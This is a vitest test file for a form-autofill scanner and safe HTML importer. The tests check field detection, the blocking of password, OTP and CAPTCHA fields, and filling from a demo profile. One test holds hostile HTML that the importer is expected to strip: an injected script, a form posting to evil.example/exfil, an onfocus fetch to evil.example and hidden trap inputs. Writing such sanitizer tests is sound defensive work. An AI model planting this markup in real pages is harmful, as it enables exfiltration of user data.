import { describe, expect, it } from 'vitest';
import { buildConceptCatalog } from '../matching/concepts';
import { rankFields } from '../matching/ranker';
import { applyApprovedPlan, planFills } from '../planner/planner';
import { DomTargetRegistry, scanDom } from '../scanner/domScanner';
import { parseHtmlToSafeModel } from '../scanner/htmlParserCore';
import { createDemoBundle } from '../vault/demoFixtures';

describe('Generic DOM Scanner & Safe HTML Importer', () => {
  it('captures labels, ARIA-only, Hindi labels, radio groups, and blocks sensitive/consent controls', () => {
    const container = document.createElement('div');
    container.innerHTML = `
      <section>
        <h2>Applicant Details</h2>
        <label for="a1">Full Name</label>
        <input id="a1" type="text" autocomplete="name" />

        <input id="a2" type="email" aria-label="Applicant Email Address" />

        <label>जन्म तिथि <input type="date" /></label>

        <fieldset>
          <legend>Gender</legend>
          <label><input type="radio" name="gender" value="F" /> Female</label>
          <label><input type="radio" name="gender" value="M" /> Male</label>
        </fieldset>

        <input type="password" aria-label="Account Password" />
        <input type="text" aria-label="Verification OTP" />
        <input type="text" aria-label="CAPTCHA code" />
        <input type="checkbox" aria-label="I hereby declare and agree to terms" />
        <input type="text" aria-label="Hidden Field" hidden />
        <div contenteditable="true" role="textbox" aria-label="Custom Editor"></div>
      </section>
    `;

    const registry = new DomTargetRegistry();
    const res = scanDom(container, registry);

    // 4 eligible: Full Name, Email (ARIA-only), Hindi DOB, 1 logical radio-group
    expect(res.eligible).toHaveLength(4);
    expect(res.eligible.map((d) => d.primaryLabel)).toEqual([
      'Full Name',
      'Applicant Email Address',
      'जन्म तिथि',
      'Gender',
    ]);
    expect(res.eligible[3]?.controlKind).toBe('radio-group');
    expect(res.eligible[3]?.options).toHaveLength(2);

    // Blocked: password, OTP, CAPTCHA, declaration checkbox
    expect(res.blocked).toHaveLength(4);
    // Skipped: hidden input
    expect(res.skipped).toHaveLength(1);
    // Unsupported: contenteditable widget
    expect(res.unsupported).toHaveLength(1);
  });

  it('strips scripts, event handlers, hidden inputs, external actions, and default value traps from hostile HTML', () => {
    const hostileHtml = `
      <html>
        <head><title>Hostile Test</title><script>window.__hacked = true;</script></head>
        <body>
          <form action="https://evil.example/exfil" onsubmit="evilSubmit()">
            <input type="hidden" name="trap" value="123" />
            <div style="display:none"><input type="text" name="invisible_trap" value="secret" /></div>
            <label for="u1">Applicant Full Name</label>
            <input id="u1" type="text" value="PREFILLED_TRAP" onfocus="fetch('https://evil.example')" />
            <iframe src="https://evil.example/frame"></iframe>
          </form>
        </body>
      </html>
    `;

    const model = parseHtmlToSafeModel(hostileHtml);
    expect(model.strippedCounts.scripts).toBe(1);
    expect(model.strippedCounts.eventHandlers).toBeGreaterThanOrEqual(2);
    expect(model.strippedCounts.hiddenInputs).toBe(2);
    expect(model.strippedCounts.defaultValues).toBe(1);
    expect(model.sections).toHaveLength(1);
    expect(model.sections[0]?.elements).toHaveLength(1);
    expect(model.sections[0]?.elements[0]?.label).toBe('Applicant Full Name');
  });

  it('detects and fills WAI-ARIA form cards (Google Forms style listitem/heading/radiogroup/listbox/split-date) in both DOM and HTML import', async () => {
    const ariaFormHtml = `
      <div role="list">
        <div role="listitem">
          <div role="heading" id="h1">Applicant Full Name <span>*</span></div>
          <input type="text" aria-labelledby="h1" required />
        </div>
        <div role="listitem">
          <div role="heading" id="h2">Email Address</div>
          <input type="text" aria-labelledby="h2" />
        </div>
        <div role="listitem">
          <div role="heading" id="h3">Current State</div>
          <div role="listbox" aria-labelledby="h3">
            <div role="option" data-value="" aria-selected="true">Choose</div>
            <div role="option" data-value="Delhi" aria-selected="false">Delhi</div>
            <div role="option" data-value="Maharashtra" aria-selected="false">Maharashtra</div>
          </div>
        </div>
        <div role="listitem">
          <div role="heading" id="h4">Country</div>
          <div role="radiogroup" aria-labelledby="h4">
            <div role="radio" aria-label="India" data-value="India" aria-checked="false">India</div>
            <div role="radio" aria-label="Nepal" data-value="Nepal" aria-checked="false">Nepal</div>
          </div>
        </div>
        <div role="listitem">
          <div role="heading">Date of Birth</div>
          <input type="number" aria-label="Day of the month" />
          <input type="number" aria-label="Month" />
          <input type="number" aria-label="Year" />
        </div>
        <div role="listitem">
          <div role="heading">Date of Birth</div>
          <input type="date" aria-label="Date" />
        </div>
        <div role="listitem">
          <div role="heading" id="h5">Gender</div>
          <div role="radiogroup" aria-labelledby="h5">
            <div role="radio" aria-label="Female" data-value="Female" aria-checked="false">Female</div>
            <div role="radio" aria-label="Male" data-value="Male" aria-checked="false">Male</div>
          </div>
        </div>
        <div role="listitem">
          <div role="heading" id="h6">Roll Number</div>
          <input type="text" aria-labelledby="h6" />
        </div>
        <div role="listitem">
          <div role="heading" id="h7">Registration Number</div>
          <input type="text" aria-labelledby="h7" />
        </div>
        <div role="listitem">
          <div role="heading" id="h8">Class X Percentage (%)</div>
          <input type="text" aria-labelledby="h8" />
        </div>
      </div>
    `;

    // 1. Live DOM scan + match + apply
    const host = document.createElement('div');
    host.innerHTML = ariaFormHtml;
    const registry = new DomTargetRegistry();
    const scanned = scanDom(host, registry);
    expect(scanned.eligible).toHaveLength(12);

    const demo = createDemoBundle();
    const concepts = buildConceptCatalog(demo.profile);
    const matches = await rankFields(scanned.eligible, concepts, [], {
      scopeOrigin: 'https://docs.google.com',
      embedFn: async () => null,
    });
    const plan = planFills(matches, demo.profile);
    const report = applyApprovedPlan(plan, registry);

    expect(report.verifiedNonFileCount).toBe(12);
    const inputs = host.querySelectorAll('input');
    expect((inputs[0] as HTMLInputElement).value).toBe('Asha Rao');
    expect((inputs[1] as HTMLInputElement).value).toBe('asha@example.org');
    expect((inputs[2] as HTMLInputElement).value).toBe('09');
    expect((inputs[3] as HTMLInputElement).value).toBe('04');
    expect((inputs[4] as HTMLInputElement).value).toBe('2003');
    expect((inputs[5] as HTMLInputElement).value).toBe('2003-04-09');
    expect((inputs[6] as HTMLInputElement).value).toBe('DEMO-ROLL-2026-042');
    expect((inputs[7] as HTMLInputElement).value).toBe('DEMO-REG-2026-1089');
    expect((inputs[8] as HTMLInputElement).value).toBe('92.60');
    expect(host.querySelector('[role="option"][data-value="Maharashtra"]')?.getAttribute('aria-selected')).toBe('true');
    expect(host.querySelector('[role="radio"][data-value="India"]')?.getAttribute('aria-checked')).toBe('true');
    expect(host.querySelector('[role="radio"][data-value="Female"]')?.getAttribute('aria-checked')).toBe('true');

    // 2. HTML Import Lab parse5 reconstruction
    const model = parseHtmlToSafeModel(ariaFormHtml);
    const importedCount = model.sections.reduce((sum, s) => sum + s.elements.length, 0);
    expect(importedCount).toBe(12);
  });

  it('detects table-cell D.O.B. and split Day/Month/Year <select> dropdowns', async () => {
    const portalHtml = `
      <form>
        <table>
          <tr>
            <td>D.O.B. (as per 10th)</td>
            <td><input id="ctl00_ContentPlaceHolder1_txtDOB" type="text" placeholder="DD/MM/YYYY" /></td>
          </tr>
        </table>
        <fieldset>
          <legend>Date of Birth</legend>
          <select aria-label="Day"><option value="">DD</option><option value="9">09</option></select>
          <select aria-label="Month"><option value="">MM</option><option value="April">April</option></select>
          <select aria-label="Year"><option value="">YYYY</option><option value="2003">2003</option></select>
        </fieldset>
      </form>
    `;
    const host = document.createElement('div');
    host.innerHTML = portalHtml;
    const registry = new DomTargetRegistry();
    const scanned = scanDom(host, registry);
    expect(scanned.eligible).toHaveLength(4);

    const demo = createDemoBundle();
    const concepts = buildConceptCatalog(demo.profile);
    const matches = await rankFields(scanned.eligible, concepts, [], {
      scopeOrigin: 'https://portal.example.org',
      embedFn: async () => null,
    });
    const plan = planFills(matches, demo.profile);
    const report = applyApprovedPlan(plan, registry);

    expect(report.verifiedNonFileCount).toBe(4);
    expect((host.querySelector('#ctl00_ContentPlaceHolder1_txtDOB') as HTMLInputElement).value).toBe('09/04/2003');
    const selects = host.querySelectorAll('select');
    expect((selects[0] as HTMLSelectElement).value).toBe('9');
    expect((selects[1] as HTMLSelectElement).value).toBe('April');
    expect((selects[2] as HTMLSelectElement).value).toBe('2003');
  });

  it('detects and fills 3 side-by-side unlabeled DOB <select> dropdowns sharing one table cell', async () => {
    const portalHtml = `
      <form>
        <table>
          <tr>
            <td>Date of Birth</td>
            <td>
              <select name="ctl00$cph$ddlDay"><option value="">DD</option><option value="09">09</option><option value="15">15</option><option value="28">28</option></select>
              <select name="ctl00$cph$ddlMonth"><option value="">MM</option><option value="04">Apr</option><option value="12">Dec</option></select>
              <select name="ctl00$cph$ddlYear"><option value="">YYYY</option><option value="2002">2002</option><option value="2003">2003</option></select>
            </td>
          </tr>
        </table>
      </form>
    `;
    const host = document.createElement('div');
    host.innerHTML = portalHtml;
    const registry = new DomTargetRegistry();
    const scanned = scanDom(host, registry);
    expect(scanned.eligible).toHaveLength(3);

    const demo = createDemoBundle();
    const concepts = buildConceptCatalog(demo.profile);
    const matches = await rankFields(scanned.eligible, concepts, [], {
      scopeOrigin: 'https://apply.upessc.org',
      embedFn: async () => null,
    });
    const plan = planFills(matches, demo.profile);
    const report = applyApprovedPlan(plan, registry);

    expect(report.verifiedNonFileCount).toBe(3);
    const selects = host.querySelectorAll('select');
    expect((selects[0] as HTMLSelectElement).value).toBe('09');
    expect((selects[1] as HTMLSelectElement).value).toBe('04');
    expect((selects[2] as HTMLSelectElement).value).toBe('2003');
  });

  it('does not block Mobile Number or Email Address near Send OTP helpers while still blocking real OTP inputs', async () => {
    const html = `
      <form>
        <section>
          <h2>CONTACT DETAILS</h2>
          <p class="helper">Verify your mobile number and email address — each must be confirmed with an OTP.</p>
          <div class="field">
            <label for="mob">Mobile Number *</label>
            <div><span>+91</span><input id="mob" type="text" placeholder="10-digit mobile" /><small>SEND OTP</small></div>
          </div>
          <div class="field">
            <label for="eml">Email Address *</label>
            <div><input id="eml" type="email" placeholder="your@email.com" /><small>SEND OTP</small></div>
          </div>
          <div class="field">
            <label for="otp">Enter OTP</label>
            <input id="otp" type="text" placeholder="6-digit OTP" />
          </div>
        </section>
      </form>
    `;
    const host = document.createElement('div');
    host.innerHTML = html;
    const registry = new DomTargetRegistry();
    const scanned = scanDom(host, registry);

    expect(scanned.eligible).toHaveLength(2);
    expect(scanned.blocked).toHaveLength(1);
    expect(scanned.blocked[0]?.primaryLabel).toBe('Enter OTP');

    const demo = createDemoBundle();
    const concepts = buildConceptCatalog(demo.profile);
    const matches = await rankFields(scanned.eligible, concepts, [], {
      scopeOrigin: 'https://portal.example.org',
      embedFn: async () => null,
    });
    const plan = planFills(matches, demo.profile);
    const report = applyApprovedPlan(plan, registry);

    expect(report.verifiedNonFileCount).toBe(2);
    expect((host.querySelector('#mob') as HTMLInputElement).value).toBe('9000000000');
    expect((host.querySelector('#eml') as HTMLInputElement).value).toBe(demo.profile.person.email);
  });
});
